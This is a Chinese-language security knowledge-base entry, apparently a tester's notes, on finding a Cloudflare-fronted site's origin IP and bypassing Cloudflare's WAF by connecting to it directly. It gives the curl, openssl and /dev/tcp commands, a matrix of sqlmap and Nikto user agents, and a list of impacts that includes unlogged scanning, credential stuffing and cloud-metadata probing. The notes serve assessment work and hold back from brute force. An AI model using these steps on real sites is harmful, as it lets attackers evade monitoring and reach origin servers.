# Cloudflare 源站直连 → 边缘 WAF 整体绕过（含负向校准）

## 前提
- 对外域名由 Cloudflare 前置，但源站 IP 公网可达、未配置「只放行 CF 回源段」。
- 源站 IP 来源：证书反查（FOFA `cert="<域名>"`、crt.sh）、DNS 历史、密码重置邮件头、前端注释里的裸 IP。
- 零凭据、只读 GET 即可定性；全程 `curl -sk --noproxy '*' --http1.1`（该族站点经 mitm 代理 TLS 会 `unexpected_eof`，代理会直接造出假阴性）。

## 步骤 1 · 源站确权（两个独立证据）
**A. 证书**
```bash
echo | openssl s_client -connect <IP>:443 -servername <域名> 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
```
判据：`subject=CN=<域名>`、SAN 含 `<域名>`/`www.<域名>`、`verify=0`。
> 不要套「必须 Cloudflare Origin CA」的旧模板：Let's Encrypt 单域证书的源站同样成立（本族即 `Let's Encrypt YR1`）。反过来，证书 CN 不是目标域 ⇒ 打错主机，立即停。

**B. 字节级同一性（最强判据）**
```bash
curl -sk --noproxy '*' --http1.1        https://<域名>/ -o edge.html -D edge.hdr
curl -sk --noproxy '*' --http1.1 --resolve <域名>:443:<IP> https://<域名>/ -o orig.html -D orig.hdr
sha256sum edge.html orig.html; grep -i '^server' edge.hdr orig.hdr
```
判据：两 body sha256 相同；`Server` 分别为 `cloudflare` 与 `nginx`。
再取两个不同响应做交叉：随机路径 404 与不存在的 API 路由 404，两侧 sha256 也应相同（本族 1849B / 70B 两档均逐字节一致）——只比首页可能被缓存干扰。

## 步骤 2 · WAF 差分（核心，必须矩阵化）
| 触发族 | 经 Cloudflare | 直连源站 |
|---|---|---|
| `User-Agent: sqlmap/1.7.2#stable` | 403 / 17B / `error code: 1010` | **200 / 完整业务 JSON** |
| `User-Agent: Nikto/2.5.0` | 403 / 17B / `error code: 1010` | **200 / 完整业务 JSON** |
| `CF-Connecting-IP: 1.2.3.4` | 403 / 17B / `error code: 1000` | **200** |
| `Nuclei` / `python-requests` / `curl` / 空 UA | 200 | 200 |

判据：同一路径、同一方法、同一 body，边缘 403 而源站 200，且在**多条路径上 3/3 复现**（本族 `/api/v1/payment-methods`、`/api/v1/hero-slides?page=home`、`/api/v1/auth/referral-check?code=...`）。
⚠ CF 的 UA 黑名单很窄：只测 curl/Nuclei 会全部 200，从而错误地得出「没有 WAF」。至少要覆盖 `sqlmap` + `Nikto` 两个已知签名，并单独测 CF 专属头。

## 步骤 3 · 负向校准（决定严重度，务必做）
直连源站后重新测应用自身的控制：
```bash
curl -sk --noproxy '*' --http1.1 --resolve <域名>:443:<IP> https://<域名>/api/v1/admin/users -w '%{http_code}\n'   # 无 token → 401
curl ... -H 'Authorization: Bearer <普通用户 token>' ...                                                          # → 403 Unauthorized admin access required
```
再测限速：把登录口打满，比较「经 CF」与「直连源站」的剩余次数/`Retry-After`，若两者落在同一桶（本族 ABAB 交替 10 发 rem 严格 9→0 递减，且另一 CF 边缘 IP 同刻亦 429）⇒ **限速未被绕过**。
结论口径：绕过的是 CF 的 UA/IP 黑名单类请求过滤（WAF/bot 管理），不是应用鉴权与限速。不要定 high。

## 步骤 4 · 端口面（DNS 层不可见）
串行建连（并发会把限速丢包误判成端口关闭）：
```bash
for p in 22 80 443; do timeout 5 bash -c "echo >/dev/tcp/<IP>/$p" && echo "$p open"; done
```
本族：22 开放，banner `SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.18`，`root` 与随机用户均 `Permission denied (publickey)`（仅公钥）⇒ 只登记暴露面，不做口令爆破。

## 影响
1. 验证者可**无告警**地对源站做全量扫描/模糊测试/凭据填充：CF 的 WAF、bot 管理、访问日志全部失效，痕迹只留在源站主机。
2. 源站 22 端口独立暴露，不经 CF、不在 DNS 里。
3. 源站在云厂商（本族 AS8075 Azure / Moses Lake），后续可评估云 metadata 面（169.254.169.254），同样不经 CF。

## 常见失败原因
1. 没加 `--noproxy '*'` → TLS 断连或响应被改写，全阴性。
2. 只跑 DNS 解析就下结论：CDN 域名永远解析到边缘，必须 `--resolve` 或直接对 IP 发 `Host:`。
3. 只测一个 UA / 只看首页 → CF 黑名单窄、首页可能被缓存，得出「无 WAF」的假阴性。
4. 把源站证书 CN 不符的 IP 当源站（同 IP 多站/他站）→ 先做证书 + sha256 双确权。
5. 把应用层 401/403 记成「绕过成果」→ 必须做步骤 3 的负向校准。

## 证伪条件
- `--resolve` 到该 IP 返回其他站点内容，或证书 CN 非目标域；
- 或 `UA=sqlmap` 直连源站同样返回 403（说明源站自己也有 WAF）；
- 或源站与边缘 body sha256 不一致。

## 关联
- 通用模板（要求 CF Origin CA，适用于另一类部署）：kb#27811。
- 同技法 + catch-all vhost + UA/JNDI/CF-Connecting-IP 三族差分：kb#28247。
- 源站直连后的 22/3306 暴露面取证：kb#28248。
- 同一目标的其它面：kb#28830（80→443 跳转体泄露 nginx 1.18.0）、kb#28800（登录计时枚举 + 限速语义）、kb#28795（自邀返利）、kb#28855（入金凭证 TOCTOU）、kb#28875（Reverb 频道授权）、kb#28780（Laravel 模型绑定异常回显）。